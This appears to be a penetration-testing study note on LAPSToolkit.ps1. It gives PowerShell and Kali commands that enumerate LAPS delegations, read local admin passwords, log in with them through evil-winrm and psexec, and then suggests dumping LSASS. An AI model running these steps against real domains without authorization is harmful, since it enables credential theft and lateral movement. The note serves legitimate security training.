# LAPSToolkit.ps1

## When

The domain uses LAPS (Local Administrator Password Solution) and you need to know which computers have a managed local admin password, and who can read it.

## Goal

Find the computers with LAPS, the groups delegated to read the passwords, and the accounts with extended rights on the LAPS attributes.

## Enumeration

### Load the script

```powershell
. .\LAPSToolkit.ps1
```

> The dot at the start is required: it loads the functions into the current session. Running `.\LAPSToolkit.ps1` alone executes the file and the functions disappear.

### What to look for

```powershell
Get-LAPSComputers
Find-LAPSDelegatedGroups
Find-AdmPwdExtendedRights
```

| Command | Answers |
| --- | --- |
| `Get-LAPSComputers` | which computers have a LAPS password, and when it expires |
| `Find-LAPSDelegatedGroups` | which groups can read the password (the usual path) |
| `Find-AdmPwdExtendedRights` | which accounts have extended rights on the LAPS attributes |

> The interesting part is rarely the password itself: it is **who was delegated access**. If your user is in a delegated group, you can read the local admin password of every managed host.

### Read the password

```powershell
Get-LAPSComputers | Where-Object {$_.Password -ne $null} | Select-Object ComputerName,Password
```

> Only returns passwords your account is allowed to read. An empty `Password` column means you are not delegated.

## Attacks

### From Kali

```shell
nxc ldap <dc> -u '<user>' -p '<pass>' -M laps
```

> Dumps the LAPS passwords readable by the account, without uploading anything. The fastest check before running the toolkit.

### Use the password

```shell
evil-winrm -i <ip> -u Administrator -p '<laps-password>'
impacket-psexec Administrator:'<laps-password>'@<ip>
```

> The LAPS password is the **local** Administrator password of that host. It does not work on other machines, and it is not a domain credential.

## Next

| Finding | Go to |
| --- | --- |
| LAPS password read | local admin on that host, then dump LSASS |
| Delegated group found | check if your user is a member |
| No LAPS rights | [[LAPS\|LAPS]] for other paths |
| Full playbook | [[OSCP/TTP/🗄️ Active Directory/Playbook\|Assumed Breach]] |

## Related

- [[LAPS|LAPS]]
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index|Enumeration]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]

## References

- https://github.com/leoloobeek/LAPSToolkit
